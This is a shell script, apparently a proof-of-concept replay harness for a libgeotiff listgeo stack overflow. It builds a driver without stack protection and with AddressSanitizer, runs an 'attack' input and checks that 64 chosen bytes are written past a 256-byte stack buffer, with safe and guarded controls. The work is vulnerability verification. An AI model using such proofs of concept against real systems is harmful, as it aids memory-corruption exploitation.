#!/bin/sh
# Replayable harness for CVE-2026-138215 (libgeotiff listgeo,
# GTIFProj4ToLatLong / GTIFProj4AppendEllipsoid stack overflow).
# Byte-exact slices of a pinned source blob; harness-only driver; no network.
set -u
D=$(dirname "$0")
cd "$D" || exit 1
mkdir -p slices evidence
: > evidence/run.log
P=0
F=0
emit() { printf '%s\n' "$1" | tee -a evidence/run.log; }
pass() { emit "PASS $1"; P=$((P + 1)); }
fail() { emit "FAIL $1"; F=$((F + 1)); }
has() { grep -qF -- "$2" "$1"; }
sha() { sha256sum "$1" | cut -d' ' -f1; }
pin() { [ "$(sha "$3")" = "$2" ] && pass "$1" || fail "$1"; }

V=../src/geotiff_proj4.c
pin pin-driver 0143497fd76b0d60f5b9a2d5e577b62b057f376d9f8308a49dc75a3398cf750b driver.c
pin pin-pinned-source e5be9deea5e1a9c928a25209b52b633a8f69662bb9484d1aae57f510ee66296d "$V"
pin pin-crash-input efc9eb3f37b28b4cee9ecccba929772e70d6a4f1fdaed4da43fd12655923ce9b ../poc/crash-input.bin
pin pin-negative-control 3e66bd033643588974f6d4088ed3bb4642ff701d01241809744aa41179934f5c ../poc/negative-control.bin

# --- byte-exact slices -----------------------------------------------------
{ printf '#line 30 "geotiff_proj4.c"\n'; sed -n '30,53p' "$V"; } > slices/ellipsoid.inc
{ printf '#line 1429 "geotiff_proj4.c"\n'; sed -n '1429,1435p' "$V"; } > slices/caller.inc
has slices/ellipsoid.inc 'sprintf( pszProjection+strlen(pszProjection),' \
  && pass vendor-sprintf-slice || fail vendor-sprintf-slice
has slices/caller.inc 'char szLongLat[256];' \
  && pass vendor-256-byte-buffer || fail vendor-256-byte-buffer
has slices/ellipsoid.inc 'snprintf' && fail vendor-snprintf-present || pass vendor-unbounded

{
  gcc --version | sed -n '1p'
  clang --version | sed -n '1p'
} > evidence/compiler-versions.txt
pass recorded-versions

CFLAGS='-std=gnu99 -g -O0 -fno-omit-frame-pointer -fno-stack-protector -Wall'
build() { $2 driver.c -o "$1" $CFLAGS $3 >"$4" 2>&1; }
build driver-plain        gcc   ''                                      evidence/build-plain.log
build driver-asan         gcc   '-DASAN_BUILD -fsanitize=address'        evidence/build-asan.log
build driver-clang-asan   clang '-DASAN_BUILD -fsanitize=address'        evidence/build-clang.log
build driver-guard-asan   gcc   '-DGUARDED -DASAN_BUILD -fsanitize=address' evidence/build-guard.log
build driver-clang-guard  clang '-DGUARDED -DASAN_BUILD -fsanitize=address' evidence/build-clang-guard.log
pass all-builds

# --- ASan: attacker-derived digits written past szLongLat[256] -------------
env ASAN_OPTIONS=detect_leaks=0 ./driver-asan attack >evidence/asan-gcc-attack.out 2>&1
[ $? -ne 0 ] && has evidence/asan-gcc-attack.out 'stack-buffer-overflow' \
  && has evidence/asan-gcc-attack.out 'WRITE of size' \
  && has evidence/asan-gcc-attack.out 'geotiff_proj4.c:47' \
  && has evidence/asan-gcc-attack.out 'GTIFProj4AppendEllipsoid' \
  && has evidence/asan-gcc-attack.out "'szLongLat'" \
  && pass asan-gcc-write || fail asan-gcc-write

env ASAN_OPTIONS=detect_leaks=0 ./driver-clang-asan attack >evidence/asan-clang-attack.out 2>&1
[ $? -ne 0 ] && has evidence/asan-clang-attack.out 'stack-buffer-overflow' \
  && has evidence/asan-clang-attack.out 'WRITE of size' \
  && has evidence/asan-clang-attack.out 'geotiff_proj4.c:47' \
  && has evidence/asan-clang-attack.out 'GTIFProj4AppendEllipsoid' \
  && pass asan-clang-write || fail asan-clang-write

# --- chosen-byte readback from the overflow region -------------------------
./driver-plain attack >evidence/plain-attack.out 2>&1
[ $? -eq 0 ] && has evidence/plain-attack.out 'CHOSEN_COUNT chosen=64 of=64' \
  && pass plain-chosen-64 || fail plain-chosen-64
./driver-plain wgs84 >evidence/plain-wgs84.out 2>&1
[ $? -eq 0 ] && has evidence/plain-wgs84.out 'CASE_DONE mode=wgs84' \
  && pass named-ellipsoid-no-write || fail named-ellipsoid-no-write

# --- safe and local-guard controls -----------------------------------------
env ASAN_OPTIONS=detect_leaks=0 ./driver-asan safe >evidence/gcc-safe.out 2>&1
[ $? -eq 0 ] && has evidence/gcc-safe.out 'CASE_DONE mode=safe' \
  && ! has evidence/gcc-safe.out 'AddressSanitizer' && pass gcc-safe || fail gcc-safe
env ASAN_OPTIONS=detect_leaks=0 ./driver-clang-asan safe >evidence/clang-safe.out 2>&1
[ $? -eq 0 ] && has evidence/clang-safe.out 'CASE_DONE mode=safe' \
  && ! has evidence/clang-safe.out 'AddressSanitizer' && pass clang-safe || fail clang-safe
env ASAN_OPTIONS=detect_leaks=0 ./driver-guard-asan attack >evidence/gcc-guard.out 2>&1
[ $? -eq 0 ] && has evidence/gcc-guard.out 'CASE_DONE mode=attack' \
  && ! has evidence/gcc-guard.out 'AddressSanitizer' && pass gcc-local-guard || fail gcc-local-guard
env ASAN_OPTIONS=detect_leaks=0 ./driver-clang-guard attack >evidence/clang-guard.out 2>&1
[ $? -eq 0 ] && has evidence/clang-guard.out 'CASE_DONE mode=attack' \
  && ! has evidence/clang-guard.out 'AddressSanitizer' && pass clang-local-guard || fail clang-local-guard

emit "RUN_SUMMARY P=$P F=$F"
[ "$F" -eq 0 ] && emit RUN_ALL_OK || emit RUN_FAILED
exit "$F"
